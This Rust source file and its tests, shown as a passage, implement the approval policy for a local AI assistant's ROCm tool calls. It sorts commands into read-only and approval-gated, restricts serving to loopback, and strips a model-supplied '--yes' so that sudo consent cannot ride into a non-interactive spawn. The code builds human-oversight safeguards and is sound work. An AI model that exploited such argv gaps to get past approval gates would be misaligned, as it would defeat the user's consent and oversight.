        && !reason.is_string()
    {
        bail!("rocm_command `reason` must be a string when present");
    }
    Ok(args)
}

/// The chat action for `rocm install driver`. Where the command only reports
/// (`only_reports`, the same decision the command itself makes) it is a
/// read-only call with no `--yes`; elsewhere it needs approval and carries
/// `--yes`.
///
/// A model-supplied `--yes` is stripped in both forms, bare and `--yes=...`,
/// as the `install sdk` arm does: the approval path appends its own bare
/// `--yes`, so a stray attached form would otherwise ride along and clap would
/// refuse the whole command, and the read-only path has no consent to grant.
pub(crate) fn chat_install_driver_action(
    mut args: Vec<String>,
    only_reports: bool,
) -> ChatRocmCommandAction {
    args.retain(|arg| arg != "--yes" && !arg.starts_with("--yes="));
    if only_reports {
        return ChatRocmCommandAction::ReadOnly(args);
    }
    ensure_flag(&mut args, "--yes");
    ChatRocmCommandAction::Approval {
        args,
        pending_title: "Install driver".to_owned(),
        command_title: "Install".to_owned(),
    }
}

pub(crate) fn chat_rocm_command_action_from_args(
    mut args: Vec<String>,
) -> Result<ChatRocmCommandAction> {
    canonicalize_chat_rocm_command(&mut args)?;
    validate_chat_rocm_command_safety(&args)?;
    let first = args.first().map(|value| value.to_ascii_lowercase());
    let second = args.get(1).map(|value| value.to_ascii_lowercase());
    match first.as_deref() {
        Some("examine" | "version" | "model" | "models" | "daemon" | "logs") => {
            Ok(ChatRocmCommandAction::ReadOnly(args))
        }
        Some("update") if !args.iter().any(|arg| arg == "--apply") => {
            Ok(ChatRocmCommandAction::ReadOnly(args))
        }
        Some("runtimes") if second.as_deref().is_none_or(|value| value == "list") => {
            Ok(ChatRocmCommandAction::ReadOnly(args))
        }
        Some("engines") if second.as_deref().is_some_and(|value| value == "list") => {
            Ok(ChatRocmCommandAction::ReadOnly(args))
        }
        Some("services")
            if second
                .as_deref()
                .is_none_or(|value| matches!(value, "list" | "logs")) =>
        {
            Ok(ChatRocmCommandAction::ReadOnly(args))
        }
        Some("automations") if second.as_deref().is_none_or(|value| value == "list") => {
            Ok(ChatRocmCommandAction::ReadOnly(args))
        }
        Some("config") if second.as_deref() == Some("show") => {
            Ok(ChatRocmCommandAction::ReadOnly(args))
        }
        Some("comfyui")
            if second
                .as_deref()
                .is_none_or(|value| matches!(value, "status" | "logs" | "log")) =>
        {
            Ok(ChatRocmCommandAction::ReadOnly(args))
        }
        Some("install") if second.as_deref() == Some("sdk") => {
            // The chat/MCP surfaces spawn `rocm` with null stdin, so
            // `interactive_terminal()` is false and the consent prompt would
            // refuse with a "re-run with `--approve-replacing-active-default`"
            // error, which the schema-constrained `install_sdk` tool gives the
            // user no way to answer.
            //
            // Not `--yes`: that flag also approves system-package installs, and
            // this spawn has no terminal on which to answer the `sudo` password
            // prompt such an install can raise. Granting it here would make the
            // vLLM/OpenMPI step run a sudo it cannot complete and abort the
            // engine auto-install that previously warned and continued. The
            // narrow flag grants exactly the consent the prompt is asking for.
            //
            // `--yes` is stripped rather than merely not added, because the
            // generic `rocm_command` tool takes a model-supplied argv: a
            // model-emitted `--yes` would otherwise reach this null-stdin spawn
            // and re-grant the system-package consent `76c6aa3c` removed. The
            // strip runs before the argv is rendered for human approval, so what
            // is shown is still what runs.
            //
            // The `--yes=...` form is stripped too. Clap rejects an attached
            // value on this flag today, so an exact-match strip happens to be
            // airtight — but only by borrowing a property of clap's error
            // taxonomy that nothing here owns. Giving `--yes` `num_args`, or a
            // clap release that starts accepting `--yes=true` on a bare `bool`,
            // would silently restore the sudo consent this strip exists to
            // remove. Matching the prefix keeps the guarantee local to this
            // function.
            args.retain(|arg| arg != "--yes" && !arg.starts_with("--yes="));
            // Withheld on `--dry-run`, which returns before the consent gate and
            // so needs no consent: `rocmd` and dash-tui omit it there for the
            // same reason, and a preview should not be recorded as carrying an
            // approval it never used.
            if !args.iter().any(|arg| arg == "--dry-run") {
                ensure_flag(&mut args, "--approve-replacing-active-default");
            }
            Ok(ChatRocmCommandAction::Approval {
                args,
                pending_title: "Install ROCm".to_owned(),
                command_title: "Install".to_owned(),
            })
        }
        Some("install") if second.as_deref() == Some("driver") => Ok(chat_install_driver_action(
            args,
            crate::driver_install::host_install_driver_only_reports(),
        )),
        Some("update") if args.iter().any(|arg| arg == "--apply") => {
            ensure_flag(&mut args, "--yes");
            Ok(ChatRocmCommandAction::Approval {
                args,
                pending_title: "Apply ROCm update".to_owned(),
                command_title: "Update".to_owned(),
            })
        }
        Some("runtimes")
            if second
                .as_deref()
                .is_some_and(|value| value == "uninstall" || value == "remove")
                && args.iter().any(|arg| arg == "--dry-run") =>
        {
            Ok(ChatRocmCommandAction::ReadOnly(args))
        }
        Some("runtimes")
            if second
                .as_deref()
                .is_some_and(|value| value == "uninstall" || value == "remove") =>
        {
            ensure_flag(&mut args, "--yes");
            Ok(ChatRocmCommandAction::Approval {
                args,
                pending_title: "Remove ROCm install".to_owned(),
                command_title: "Runtimes".to_owned(),
            })
        }
        Some("runtimes") if is_subcommand_of("runtimes", args.get(1)) => {
            Ok(ChatRocmCommandAction::Approval {
                args,
                pending_title: "Change ROCm runtime".to_owned(),
                command_title: "Runtimes".to_owned(),
            })
        }
        Some("engines") if second.as_deref() == Some("install") => {
            Ok(ChatRocmCommandAction::Approval {
                args,
                pending_title: "Install engine".to_owned(),
                command_title: "Engine".to_owned(),
            })
        }
        Some("serve") => Ok(ChatRocmCommandAction::Approval {
            args,
            pending_title: "Start local model server".to_owned(),
            command_title: "Serve".to_owned(),
        }),
        Some("services")
            if second
                .as_deref()
                .is_some_and(|value| matches!(value, "stop" | "restart")) =>
        {
            ensure_flag(&mut args, "--yes");
            Ok(ChatRocmCommandAction::Approval {
                args,
                pending_title: "Change local model server".to_owned(),
                command_title: "Services".to_owned(),
            })
        }
        Some("automations")
            if second
                .as_deref()
                .is_some_and(|value| matches!(value, "enable" | "disable")) =>
        {
            Ok(ChatRocmCommandAction::Approval {
                args,
                pending_title: "Change automation".to_owned(),
                command_title: "Automations".to_owned(),
            })
        }
        Some("config") if is_subcommand_of("config", args.get(1)) => {
            Ok(ChatRocmCommandAction::Approval {
                args,
                pending_title: "Change settings".to_owned(),
                command_title: "Config".to_owned(),
            })
        }
        Some("uninstall") if args.iter().any(|arg| arg == "--dry-run") => {
            Ok(ChatRocmCommandAction::ReadOnly(args))
        }
        Some("uninstall") => {
            ensure_flag(&mut args, "--yes");
            Ok(ChatRocmCommandAction::Approval {
                args,
                pending_title: "Uninstall ROCm CLI".to_owned(),
                command_title: "Uninstall".to_owned(),
            })
        }
        // `storage report` (the default subcommand) only measures folders, so
        // the assistant can run it directly. The two `remove-*` verbs delete
        // multi-gigabyte trees and go through the approval UI.
        Some("storage") if second.as_deref().is_none_or(|value| value == "report") => {
            Ok(ChatRocmCommandAction::ReadOnly(args))
        }
        Some("storage") if is_subcommand_of("storage", args.get(1)) => {
            ensure_flag(&mut args, "--yes");
            Ok(ChatRocmCommandAction::Approval {
                args,
                pending_title: "Free up disk space".to_owned(),
                command_title: "Storage".to_owned(),
            })
        }
        Some("comfyui") if second.as_deref() == Some("install") => {
            ensure_flag(&mut args, "--yes");
            Ok(ChatRocmCommandAction::Approval {
                args,
                pending_title: "Install ComfyUI".to_owned(),
                command_title: "ComfyUI".to_owned(),
            })
        }
        Some("comfyui") if second.as_deref() == Some("start") => {
            ensure_flag(&mut args, "--yes");
            Ok(ChatRocmCommandAction::Approval {
                args,
                pending_title: "Start ComfyUI".to_owned(),
                command_title: "ComfyUI".to_owned(),
            })
        }
        Some("comfyui") if second.as_deref() == Some("stop") => {
            ensure_flag(&mut args, "--yes");
            Ok(ChatRocmCommandAction::Approval {
                args,
                pending_title: "Stop ComfyUI".to_owned(),
                command_title: "ComfyUI".to_owned(),
            })
        }
        Some("setup") if second.as_deref().is_none_or(|value| value == "status") => {
            Ok(ChatRocmCommandAction::ReadOnly(args))
        }
        Some("setup") if second.as_deref() == Some("reset") => {
            ensure_flag(&mut args, "--yes");
            Ok(ChatRocmCommandAction::Approval {
                args,
                pending_title: "Reset first-time setup".to_owned(),
                command_title: "Setup".to_owned(),
            })
        }
        // Mirrors the daemon's `ensure_rocm_command_is_read_only`, which admits
        // the same two verbs. The daemon's arm carries the reasoning, and
        // `every_rocm_command_path_has_an_agreed_assistant_disposition` fails
        // if the two stop agreeing.
        Some("remote")
            if second
                .as_deref()
                .is_some_and(|value| matches!(value, "targets" | "status")) =>
        {
            Ok(ChatRocmCommandAction::ReadOnly(args))
        }
        // `serve`, `attach` and `stop` start, publish or tear down something on
        // another machine, so they go through approval like any other mutation.
        // So does `doctor`, which changes nothing but opens an ssh session to a
        // machine named by the model, and so is shown to the user first.
        Some("remote")
            if second
                .as_deref()
                .is_some_and(|value| matches!(value, "serve" | "attach" | "stop" | "doctor")) =>
        {
            let verb = second.as_deref().unwrap_or_default().to_owned();
            Ok(ChatRocmCommandAction::Approval {
                args,
                pending_title: format!("Remote {verb}"),
                command_title: "Remote".to_owned(),
            })
        }
        Some(command @ ("config" | "runtimes" | "storage")) => {
            bail!("{}", subcommand_refusal(command))
        }
        Some(command) => bail!("local assistant cannot use unsupported rocm command `{command}`"),
        None => bail!("rocm_command requires at least one argument"),
    }
}

fn canonicalize_chat_rocm_command(args: &mut [String]) -> Result<()> {
    if args
        .first()
        .is_some_and(|arg| arg.eq_ignore_ascii_case("comfy"))
    {
        args[0] = "comfyui".to_owned();
    }
    if args
        .first()
        .is_some_and(|arg| arg.eq_ignore_ascii_case("engine"))
    {
        bail!("use `engines` for rocm engine commands");
    }
    Ok(())
}

/// The rules a model-proposed `rocm serve` must satisfy, whoever proposes it.
///
/// Four, checked in this order and reported first-failure-wins: no
/// `--allow-public-bind`, no CPU device, a loopback `--host` if one is given,
/// and `--managed` without `--foreground`. `args` is the whole argv, starting
/// at `serve`; the caller has already decided it is one.
///
/// `actor` names who proposed the call and opens every refusal (`{actor}
/// cannot request ...`), so each surface keeps saying who was refused while the
/// rules, their order and the rest of the wording stay in this one place. The
/// chat policy passes `local assistant`; the provider-assisted planner passes
/// `provider planner`. Deleting a rule here removes it from both.
pub(crate) fn validate_serve_command_safety(args: &[String], actor: &str) -> Result<()> {
    if chat_cli_has_flag(args, "--allow-public-bind") {
        bail!("{actor} cannot request public network binding");
    }
    if serve_args_request_cpu_device(args) {
        bail!("{actor} cannot request CPU execution; ROCm GPU execution is required");
    }
    if let Some(host) = chat_cli_arg_value(args, "--host")
        && !is_loopback_host(host)
    {
        bail!("{actor} cannot request non-local host `{host}`");
    }
    if chat_cli_has_flag(args, "--foreground") || !chat_cli_has_flag(args, "--managed") {
        bail!("{actor} must request managed serving with --managed");
    }
    Ok(())
}

pub(crate) fn validate_chat_rocm_command_safety(args: &[String]) -> Result<()> {
    if let Some(first) = args.first()
        && first.eq_ignore_ascii_case("serve")
    {
        validate_serve_command_safety(args, "local assistant")?;
        // The same rule `rocm serve` applies, so an approval card is never offered
        // for a command the CLI then refuses. Only the chat policy applies it; the
        // provider-assisted planner's check has no port rule.
        let port = chat_cli_arg_value(args, "--port")
            .map(crate::serve_port::parse_serve_port)
            .transpose()
            .map_err(anyhow::Error::msg)?;
        crate::serve_port::validate_port_request(
            chat_cli_arg_value(args, "--host").unwrap_or(rocm_core::DEFAULT_LOCAL_HOST),
            crate::serve_port::PortRequest::from_flag(port),
        )?;
    }
    if args
        .first()
        .is_some_and(|arg| arg.eq_ignore_ascii_case("comfyui"))
        && args
            .get(1)
            .is_some_and(|arg| arg.eq_ignore_ascii_case("start"))
        && let Some(host) = chat_cli_arg_value(args, "--host")
        && !is_loopback_host(host)
    {
        bail!("local assistant cannot start ComfyUI on non-local host `{host}`");
    }
    if args
        .first()
        .is_some_and(|arg| arg.eq_ignore_ascii_case("install"))
        && args
            .get(1)
            .is_some_and(|arg| arg.eq_ignore_ascii_case("sdk"))
    {
        if rocm_core::runtime_is_windows()
            && chat_cli_arg_value(args, "--format")
                .is_some_and(|value| !value.eq_ignore_ascii_case("wheel"))
        {
            bail!("local assistant cannot request non-wheel ROCm installs on Windows");
        }
        let version = chat_cli_arg_value_checked(args, "--version")?;
        let build_date = chat_cli_arg_value_checked(args, "--build-date")?;
        if version.is_some() && build_date.is_some() {
            bail!("local assistant cannot request both --version and --build-date");
        }
        if version.is_some() || build_date.is_some() {
            let format = chat_cli_arg_value(args, "--format").unwrap_or("wheel");
            if !format.eq_ignore_ascii_case("wheel") {
                bail!(
                    "local assistant can only request specific TheRock wheel versions for wheel installs"
                );
            }
        }
        if let Some(version) = version {
            therock::RuntimeVersionSelector::version(version)?;
        }
        if let Some(build_date) = build_date {
            therock::RuntimeVersionSelector::build_date(build_date)?;
        }
        let Some(prefix) = chat_cli_arg_value_checked(args, "--prefix")? else {
            bail!(
                "local assistant must ask the user for a ROCm/TheRock install folder before requesting `rocm install sdk`"
            );
        };
        let prefix_path = Path::new(prefix);
        if let Some(why) = chat_install_prefix_protection(prefix_path) {
            bail!(
                "local assistant cannot request install folder `{}`: it is {why}",
                prefix_path.display()
            );
        }
    }
    Ok(())
}

// Only the unix-only respelling test calls this.
#[cfg(all(test, unix))]
fn chat_install_prefix_is_system(prefix: &Path) -> bool {
    chat_install_prefix_protection(prefix).is_some()
}

/// Why the local assistant may not install into `prefix`, if it may not: the
/// runtime-folder rule `rocm runtimes uninstall` applies to the same folder,
/// since an install folder is one a later uninstall or venv rebuild may remove.
pub(crate) fn chat_install_prefix_protection(prefix: &Path) -> Option<&'static str> {
    if prefix.as_os_str().is_empty() {
        return Some("an empty path");
    }
    rocm_core::runtime_protected_location(prefix).map(rocm_core::ProtectedLocation::describe)
}

pub(crate) fn chat_tool_call_is_read_only(call: &providers::ChatToolCall) -> bool {
    if call.name == "rocm_command" {
        return matches!(
            chat_rocm_command_action(call),
            Ok(ChatRocmCommandAction::ReadOnly(_))
        );
    }
    // `proposal_action` is read-only only when showing a proposal; approve/reject
    // mutate the proposal status and must route through approval.
    if call.name == "proposal_action" {
        return call
            .arguments
            .as_object()
            .and_then(|object| json_string(object, "action"))
            .as_deref()
            == Some("show");
    }
    matches!(
        call.name.as_str(),
        "examine"
            | "doctor"
            | "bridge_snapshot"
            | "gpu_snapshot"
            | "engines"
            | "services"
            | "service_logs"
            | "automations"
            | "natural_language_plan"
            | "path_exists"
            | "port_status"
            | "update_check"
            | "install_sdk_dry_run"
    )
}

pub(crate) fn rocm_chat_tool_requested_command(call: &providers::ChatToolCall) -> Option<String> {
    let args = rocm_chat_tool_requested_args(call)?;
    Some(format_structured_tool_call("rocm", &args))
}

pub(crate) fn rocm_chat_tool_requested_args(call: &providers::ChatToolCall) -> Option<Vec<String>> {
    let object = call.arguments.as_object()?;
    match call.name.as_str() {
        "install_sdk" => {
            let mut args = vec![
                "install".to_owned(),
                "sdk".to_owned(),
                "--channel".to_owned(),
                json_string(object, "channel").unwrap_or_else(|| "release".to_owned()),
                "--format".to_owned(),
                json_string(object, "format").unwrap_or_else(|| "wheel".to_owned()),
                // The MCP surface runs `rocm` with null stdin, so the consent
                // prompt would refuse. This keeps the tool non-interactive,
                // matching the chat `install sdk` arm. Deliberately not `--yes`:
                // that would additionally approve a `sudo` system-package
                // install this spawn has no terminal to answer.
                "--approve-replacing-active-default".to_owned(),
            ];
            if let Some(prefix) = json_string(object, "prefix") {
                args.push("--prefix".to_owned());
                args.push(prefix);
            }
            if let Some(version) = json_string(object, "version") {
                args.push("--version".to_owned());
                args.push(version);
            }
            if let Some(build_date) = json_string(object, "build_date") {
                args.push("--build-date".to_owned());
                args.push(build_date);
            }
            Some(args)
        }
        "install_engine" => {
            let engine = json_string(object, "engine")?;
            let mut args = vec!["engines".to_owned(), "install".to_owned(), engine];
            if let Some(runtime_id) = json_string(object, "runtime_id") {
                args.push("--runtime-id".to_owned());
                args.push(runtime_id);
            }
            if let Some(python_version) = json_string(object, "python_version") {
                args.push("--python-version".to_owned());
                args.push(python_version);
            }
            if object
                .get("reinstall")
                .and_then(serde_json::Value::as_bool)
                .unwrap_or(false)
            {
                args.push("--reinstall".to_owned());
            }
            Some(args)
        }
        "launch_server" => {
            let model = json_string(object, "model")?;
            let mut args = vec!["serve".to_owned(), model, "--managed".to_owned()];
            push_optional_json_cli_arg(&mut args, object, "--engine", "engine");
            push_optional_json_cli_arg(&mut args, object, "--device", "device");
            push_optional_json_cli_arg(&mut args, object, "--runtime-id", "runtime_id");
            push_optional_json_cli_arg(&mut args, object, "--env-id", "env_id");
            push_optional_json_cli_arg(&mut args, object, "--host", "host");
            if let Some(port) = object.get("port").and_then(serde_json::Value::as_u64) {
                args.push("--port".to_owned());
                args.push(port.to_string());
            }
            Some(args)
        }
        "stop_server" => {
            let service_id = json_string(object, "service_id")?;
            Some(vec![
                "services".to_owned(),
                "stop".to_owned(),
                service_id,
                "--yes".to_owned(),
            ])
        }
        "watcher_enable" => {
            let watcher = json_string(object, "watcher")?;
            let mut args = vec!["automations".to_owned(), "enable".to_owned(), watcher];
            push_optional_json_cli_arg(&mut args, object, "--mode", "mode");
            Some(args)
        }
        "watcher_disable" => {
            let watcher = json_string(object, "watcher")?;
            Some(vec![
                "automations".to_owned(),
                "disable".to_owned(),
                watcher,
            ])
        }
        "rocm_command" => match chat_rocm_command_action(call).ok()? {
            ChatRocmCommandAction::Approval { args, .. }
            | ChatRocmCommandAction::ReadOnly(args) => Some(args),
        },
        _ => None,
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::runtime_install_finalize::tests::consents_for_install_sdk_argv;
    use crate::{Cli, Command, InstallTarget};
    use clap::Parser;

    fn rocm_command_call(args: &[&str]) -> providers::ChatToolCall {
        providers::ChatToolCall {
            id: Some("test".to_owned()),
            name: "rocm_command".to_owned(),
            arguments: serde_json::json!({ "args": args }),
        }
    }

    #[test]
    fn validate_chat_tool_call_refuses_a_nested_arguments_field_for_every_tool() {
        // Every name `validate_chat_tool_call` accepts (its first `match`
        // arm), so a future change that scoped the nested-`arguments` refusal
        // to only some tools would be caught here for all of them, not just
        // the mutating ones.
        for name in [
            "examine",
            "doctor",
            "bridge_snapshot",
            "gpu_snapshot",
            "engines",
            "services",
            "service_logs",
            "automations",
            "natural_language_plan",
            "path_exists",
            "port_status",
            "rocm_command",
            "update_check",
            "install_sdk_dry_run",
            "install_sdk",
            "install_engine",
            "launch_server",
            "stop_server",
            "watcher_enable",
            "watcher_disable",
            "proposal_action",
        ] {
            let call = providers::ChatToolCall {
                id: None,
                name: name.to_owned(),
                arguments: serde_json::json!({ "arguments": {} }),
            };
            let err = validate_chat_tool_call(&call)
                .expect_err("a nested arguments field must be refused");
            assert!(
                err.to_string().contains("nested `arguments`"),
                "`{name}`: unexpected error: {err}"
            );
        }
    }

    #[test]
    fn runtimes_activate_approval_modal_uses_the_runtime_noun() {
        // `comfyui install`'s selection errors steer the user to `rocm runtimes`
        // and say "ROCm runtime". Running a mutating `rocm runtimes …` from chat
        // raises an approval modal whose title is written here, not by clap, so
        // `cli.rs`'s `runtimes_help_uses_the_runtime_noun_throughout` (which
        // covers `--help` text) cannot reach it. It said "Change ROCm install"
        // until this rename.
        let action = chat_rocm_command_action_from_args(vec![
            "runtimes".to_owned(),
            "activate".to_owned(),
            "some-runtime-key".to_owned(),
        ])
        .expect("a mutating runtimes command classifies");
        let ChatRocmCommandAction::Approval { pending_title, .. } = action else {
            panic!("`rocm runtimes activate` must require approval, got {action:?}");
        };
        assert!(
            pending_title.contains("runtime") && !pending_title.contains("install"),
            "the `runtimes` approval modal must use the `runtime` noun, got {pending_title:?}"
        );
    }

    #[test]
    fn push_optional_json_cli_arg_pushes_present_values_only() {
        let object = serde_json::json!({"reason": "because"});
        let object = object.as_object().unwrap();
        let mut args = Vec::new();
        push_optional_json_cli_arg(&mut args, object, "--reason", "reason");
        push_optional_json_cli_arg(&mut args, object, "--missing", "missing");
        assert_eq!(args, vec!["--reason".to_owned(), "because".to_owned()]);
    }

    #[test]
    fn json_string_filters_missing_and_blank_values() {
        let object = serde_json::json!({"reason": "  ", "note": "ok"});
        let object = object.as_object().unwrap();
        assert_eq!(json_string(object, "note"), Some("ok".to_owned()));
        assert_eq!(json_string(object, "reason"), None);
        assert_eq!(json_string(object, "missing"), None);
    }

    #[test]
    fn normalized_chat_rocm_command_args_strips_leading_program_name() {
        let call = rocm_command_call(&["rocm", "engines", "list"]);
        assert_eq!(
            normalized_chat_rocm_command_args(&call).unwrap(),
            vec!["engines".to_owned(), "list".to_owned()]
        );
    }

    #[test]
    fn normalized_chat_rocm_command_args_rejects_empty_and_control_characters() {
        assert_eq!(
            normalized_chat_rocm_command_args(&rocm_command_call(&[]))
                .unwrap_err()
                .to_string(),
            "rocm_command `args` must contain 1 to 64 strings"
        );
        assert!(normalized_chat_rocm_command_args(&rocm_command_call(&["rocm"])).is_err());

        for control_arg in ["engines\nlist", "engines\rlist", "engines\0list"] {
            let call = providers::ChatToolCall {
                id: None,
                name: "rocm_command".to_owned(),
                arguments: serde_json::json!({"args": [control_arg]}),
            };
            assert_eq!(
                normalized_chat_rocm_command_args(&call)
                    .unwrap_err()
                    .to_string(),
                "rocm_command arguments must not contain control characters"
            );
        }
    }

    #[test]
    fn normalized_chat_rocm_command_args_accepts_exactly_the_count_and_length_limits() {
        let max_args = vec!["engines"; 64];
        assert_eq!(
            normalized_chat_rocm_command_args(&rocm_command_call(&max_args))
                .unwrap()
                .len(),
            64
        );

        let max_len_arg = "a".repeat(512);
        let call = providers::ChatToolCall {
            id: None,
            name: "rocm_command".to_owned(),
            arguments: serde_json::json!({"args": [max_len_arg.as_str()]}),
        };
        assert_eq!(
            normalized_chat_rocm_command_args(&call).unwrap(),
            vec![max_len_arg]
        );
    }

    #[test]
    fn normalized_chat_rocm_command_args_rejects_over_limit_count_and_length() {
        let too_many_args = vec!["engines"; 65];
        assert_eq!(
            normalized_chat_rocm_command_args(&rocm_command_call(&too_many_args))
                .unwrap_err()
                .to_string(),
            "rocm_command `args` must contain 1 to 64 strings"
        );

        let too_long_arg = "a".repeat(513);
        let call = providers::ChatToolCall {
            id: None,
            name: "rocm_command".to_owned(),
            arguments: serde_json::json!({"args": [too_long_arg]}),
        };
        assert_eq!(
            normalized_chat_rocm_command_args(&call)
                .unwrap_err()
                .to_string(),
            "rocm_command argument is too long"
        );
    }

    #[test]
    fn normalized_chat_rocm_command_args_rejects_a_non_string_reason() {
        let call = providers::ChatToolCall {
            id: None,
            name: "rocm_command".to_owned(),
            arguments: serde_json::json!({"args": ["engines", "list"], "reason": 42}),
        };
        assert!(normalized_chat_rocm_command_args(&call).is_err());
    }

    #[test]
    fn chat_tool_call_mutating_install_maps_to_reviewable_rocm_command() {
        let call = providers::ChatToolCall {
            id: Some("call-1".to_owned()),
            name: "install_sdk".to_owned(),
            arguments: serde_json::json!({
                "channel": "release",
                "format": "wheel",
                "prefix": "D:\\ROCm\\therock_venvs"
            }),
        };

        assert!(!chat_tool_call_is_read_only(&call));
        validate_chat_tool_call(&call).expect("install request should validate for review");
        assert_eq!(
            rocm_chat_tool_requested_command(&call).as_deref(),
            Some(
                "rocm install sdk --channel release --format wheel --approve-replacing-active-default --prefix 'D:\\ROCm\\therock_venvs'"
            )
        );
        let approval = chat_tool_approval_request(
            &call,
            Some("TheRock is not installed yet, so I need to install ROCm first."),
        )
        .expect("approval should be built");
        assert_eq!(approval.pending_title, "Install ROCm");
        assert_eq!(approval.command_title, "Install");
        assert_eq!(
            approval.explanation.as_deref(),
            Some("TheRock is not installed yet, so I need to install ROCm first.")
        );
        assert_eq!(
            approval.args,
            vec![
                "install".to_owned(),
                "sdk".to_owned(),
                "--channel".to_owned(),
                "release".to_owned(),
                "--format".to_owned(),
                "wheel".to_owned(),
                "--approve-replacing-active-default".to_owned(),
                "--prefix".to_owned(),
                "D:\\ROCm\\therock_venvs".to_owned(),
            ]
        );
    }

    #[test]
    fn chat_install_sdk_strips_model_supplied_yes_and_skips_consent_on_dry_run() {
        // `rocm_command` carries a model-supplied argv that nothing else filters,
        // so `--yes` can arrive here. This arm exists to grant the narrow consent
        // only; letting `--yes` through would re-grant the system-package/sudo
        // consent on a spawn with no terminal to answer a password prompt.
        let classify = |args: &[&str]| -> Vec<String> {
            let action = chat_rocm_command_action_from_args(
                args.iter().copied().map(str::to_owned).collect(),
            )
            .expect("install sdk should classify");
            let ChatRocmCommandAction::Approval { args, .. } = action else {
                panic!("install sdk is a mutating command");
            };
            args
        };

        assert_eq!(
            classify(&["install", "sdk", "--prefix", "/tmp/therock", "--yes"]),
            vec![
                "install".to_owned(),
                "sdk".to_owned(),
                "--prefix".to_owned(),
                "/tmp/therock".to_owned(),
                "--approve-replacing-active-default".to_owned(),
            ]
        );

        // A dry run returns before the consent gate, so it is not given a consent
        // it never uses — matching the dry-run-aware sibling arms.
        assert_eq!(
            classify(&["install", "sdk", "--prefix", "/tmp/therock", "--dry-run"]),
            vec![
                "install".to_owned(),
                "sdk".to_owned(),
                "--prefix".to_owned(),
                "/tmp/therock".to_owned(),
                "--dry-run".to_owned(),
            ]
        );

        // Both together: the strip is unconditional, so `--yes` still does not
        // survive into a preview spawn, and the dry run still gains no consent.
        // A model that emits both must not end up with either flag.
        assert_eq!(
            classify(&[
                "install",
                "sdk",
                "--prefix",
                "/tmp/therock",
                "--yes",
                "--dry-run",
            ]),
            vec![
                "install".to_owned(),
                "sdk".to_owned(),
                "--prefix".to_owned(),
                "/tmp/therock".to_owned(),
                "--dry-run".to_owned(),
            ]
        );
    }

    #[test]
    fn chat_install_sdk_strips_a_model_supplied_yes_in_both_its_bare_and_attached_forms() {
        // `--yes` and `--yes=true` are both model-supplied argv that reach the
        // chat arm intact: neither `canonicalize_chat_rocm_command` nor
        // `validate_chat_rocm_command_safety` splits or rejects either. Whichever
        // form survives re-grants into a null-stdin spawn the system-package/sudo
        // consent `76c6aa3c` removed, with no terminal to answer the password
        // prompt, so the strip has to catch both.
        let classify = |args: &[&str]| -> Vec<String> {
            let action = chat_rocm_command_action_from_args(
                args.iter().copied().map(str::to_owned).collect(),
            )
            .expect("install sdk should classify");
            let ChatRocmCommandAction::Approval { args, .. } = action else {
                panic!("install sdk is a mutating command");
            };
            args
        };

        // Both terms of `arg != "--yes" && !arg.starts_with("--yes=")` are driven
        // here, and each alone: the bare form is caught only by the first, the
        // `=` forms only by the second, so dropping either term reddens this test
        // on its own rather than leaving one half to a sibling.
        for supplied in ["--yes", "--yes=true", "--yes=1", "--yes=false"] {
            let args = classify(&["install", "sdk", "--prefix", "/tmp/therock", supplied]);
            assert!(
                !args.iter().any(|arg| arg.starts_with("--yes")),
                "`{supplied}` must not survive the chat strip, got {args:?}"
            );
            assert_eq!(
                args,
                vec![
                    "install".to_owned(),
                    "sdk".to_owned(),
                    "--prefix".to_owned(),
                    "/tmp/therock".to_owned(),
                    "--approve-replacing-active-default".to_owned(),
                ],
                "stripping `{supplied}` must leave the rest of the argv and the narrow consent alone"
            );
        }

        // Future-proofing, not a guard on the `--yes=` term this test's other
        // assertions pin: `--yes-not-a-flag` survives both the exact-match strip
        // that preceded that term and the two-term strip that replaced it, so it
        // would pass on either. What it does catch is the next edit — widening
        // the second term to `starts_with("--yes")` to "simplify" it would start
        // eating every argv token that merely begins the same way, silently
        // dropping arguments the model legitimately sent.
        let args = classify(&[
            "install",
            "sdk",
            "--prefix",
            "/tmp/therock",
            "--yes-not-a-flag",
        ]);
        assert!(
            args.iter().any(|arg| arg == "--yes-not-a-flag"),
            "the strip must match `--yes` and `--yes=…`, not every token starting with \
             `--yes`, got {args:?}"
        );

        // Second layer, and only the second: clap also refuses an attached value
        // on this flag, so even an unstripped `--yes=true` would not parse today.
        // That is what the strip above deliberately stops depending on — pinned
        // here so a later `num_args` on `--yes` shows up as a failure of the
        // backstop rather than passing unnoticed.
        for attached in ["--yes=true", "--yes=1", "--yes=false"] {
            let error = match Cli::try_parse_from(["rocm", "install", "sdk", attached]) {
                Ok(cli) => panic!("`{attached}` must not parse, got {cli:?}"),
                Err(error) => error,
            };
            assert_eq!(
                error.kind(),
                clap::error::ErrorKind::TooManyValues,
                "expected clap to reject the attached value on {attached}: {error}"
            );
        }

        // Control: the bare form does parse, so the assertions above are about
        // the `=`-form and not about `--yes` being rejected outright.
        let cli = Cli::try_parse_from(["rocm", "install", "sdk", "--yes"])
            .expect("the bare flag is the form the chat arm strips");
        match cli.command {
            Some(Command::Install {
                target: InstallTarget::Sdk { yes, .. },
            }) => assert!(yes),
            other => panic!("expected `install sdk`, got {other:?}"),
        }
    }

    #[test]
    fn chat_tool_call_mutating_install_accepts_requested_build_date() {
        let call = providers::ChatToolCall {
            id: Some("call-date".to_owned()),
            name: "rocm_command".to_owned(),
            arguments: serde_json::json!({
                "args": ["install", "sdk", "--channel", "release", "--format", "wheel", "--prefix", "D:\\ROCm\\therock_venvs", "--build-date", "06052026"],
                "reason": "The user asked for the TheRock build from 2026-06-05."
            }),
        };

        validate_chat_tool_call(&call).expect("date-specific install should validate for review");
        assert!(!chat_tool_call_is_read_only(&call));
        assert_eq!(
            rocm_chat_tool_requested_command(&call).as_deref(),
            Some(
                "rocm install sdk --channel release --format wheel --prefix 'D:\\ROCm\\therock_venvs' --build-date 06052026 --approve-replacing-active-default"
            )
        );
        let approval =
            chat_tool_approval_request(&call, Some("Install the requested TheRock build."))
                .expect("approval should be built");
        assert_eq!(approval.pending_title, "Install ROCm");
        assert_eq!(
            approval.args,
            vec![
                "install".to_owned(),
                "sdk".to_owned(),
                "--channel".to_owned(),
                "release".to_owned(),
                "--format".to_owned(),
                "wheel".to_owned(),
                "--prefix".to_owned(),
                "D:\\ROCm\\therock_venvs".to_owned(),
                "--build-date".to_owned(),
                "06052026".to_owned(),
                "--approve-replacing-active-default".to_owned(),
            ]
        );
    }

    #[test]
    fn chat_tool_call_rejects_mutating_install_without_user_folder() {
